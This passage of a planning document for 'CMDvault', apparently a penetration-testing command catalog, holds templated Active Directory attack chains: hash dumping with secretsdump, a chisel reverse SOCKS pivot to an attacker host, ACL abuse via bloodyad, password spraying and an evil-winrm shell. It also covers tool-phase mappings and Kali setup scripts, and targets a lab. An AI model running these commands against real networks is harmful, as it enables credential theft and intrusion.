| 3 | `secretsdump.py {{domain}}/admin@{{dc}} -hashes :{{hash}}` | If relay elevated |

### 4. Chisel reverse pivot

| Step | Command | Comment |
|------|---------|---------|
| 1 | On attacker: `chisel server -p {{lport}} --reverse` | Listen |
| 2 | On victim: `./chisel client {{lhost}}:{{lport}} R:socks` | Reverse SOCKS |
| 3 | `proxychains4 nxc smb {{subnet}} -u '' -p ''` | Scan internal via proxy |

### 5. BloodHound → ACL path → dacledit

| Step | Command | Comment |
|------|---------|---------|
| 1 | `bloodhound-python -u {{user}} -p '{{password}}' -d {{domain}} -c All --zip` | Ingest |
| 2 | *Manual: find path to GenericAll on user* | BloodHound UI |
| 3 | `bloodyad --host {{dc}} -d {{domain}} -u {{user}} -p '{{password}}' add genericAll {{target}} {{user}}` | Abuse path |

### 6. NXC spray → winrm → loot

| Step | Command | Comment |
|------|---------|---------|
| 1 | `nxc smb {{subnet}} -u {{userlist}} -p 'Spring2024!' --continue-on-success` | Spray |
| 2 | `nxc winrm {{target}} -u 'j.doe' -p 'Spring2024!'` | Validated account |
| 3 | `evil-winrm -i {{target}} -u j.doe -p 'Spring2024!'` | Interactive shell |

---

## `classifyPhase()` tool map additions (code)

When seeding, also extend `lib/phases.ts` `TOOL_PHASE` for tools not yet mapped:

| Tool | Suggested phase |
|------|-----------------|
| netexec, netexec3 | enumeration |
| certutil, bitsadmin | utility |
| evil-ssdp, bettercap, coercer, petitpotam | exploitation |
| ligolo, ligolo-ng, xfreerdp, impacket-smbserver | lateral / utility |
| enum4linux-ng, nuclei, arjun, kiterunner, kr | enumeration |
| commix, evil-ssdp | exploitation |
| bloodyad, rubeus, mimikatz, seatbelt, accesschk | privesc |
| responder, ntlmrelayx | exploitation |

---

## Proposed placeholder set: `lab`

| Placeholder | Default |
|-------------|---------|
| target | 10.10.10.1 |
| ip | 10.10.10.1 |
| port | 443 |
| url | http://10.10.10.1 |
| domain | corp.htb |
| dc | 10.10.10.2 |
| user | administrator |
| password | Password123! |
| lhost | 10.10.14.5 |
| lport | 4444 |
| wordlist | /usr/share/seclists/Discovery/Web-Content/common.txt |
| subnet | 10.10.10.0/24 |
| interface | tun0 |

---

## Verify on Kali

SSH: **`akgcyber@kali.local`** — `~/.ssh/config` forces **`192.168.1.83`** (mDNS alone may resolve the wrong IP).

```bash
cd /path/to/CMDvault
ssh kali.local 'bash -s' < scripts/verify-kali-catalog.sh
```

On Kali, install catalog dependencies once:

```bash
scp scripts/install-missing-kali-tools.sh kali.local:/tmp/
ssh kali.local 'sudo bash /tmp/install-missing-kali-tools.sh'
ssh kali.local 'bash -s' < scripts/verify-kali-catalog.sh
```

Last verified on Kali 7.1.5 — **0** misses in `verify-kali-catalog.sh` after install.

## Implementation status

- [x] `lib/seed-catalog.json` + `lib/seed-vault.ts` (merge by command name)
- [x] Kali tool install + verify scripts
- [x] Impacket → `impacket-*`, Certipy → `certipy-ad`, NetExec → `nxc`

## Implementation plan (historical)

1. Add `lib/seed-commands.ts` — array of `{ name, command, description, tags: string[], steps?: { command, comment }[] }`.
2. Expand `lib/db.ts` seed: tags, placeholders, placeholder set `lab`, all commands (idempotent: only when `commands` table empty OR explicit `SEED_VERSION` migration).
3. Extend `TOOL_PHASE` in `lib/phases.ts` (`netexec`, `ligolo-ng`, etc.).
4. Optional: `npm run seed:import` to merge into existing DB without wiping user data.

---

## Your feedback

Please reply with:

- Sections to **drop** or **trim**
- **Tag** naming preferences (e.g. keep `NetExec` as tag vs only `nxc` in command text)
- Whether **offensive persistence / ticket** commands should be included in default seed
- If duplicate **nxc** vs **impacket** entries are too noisy (prefer one canonical line per action?)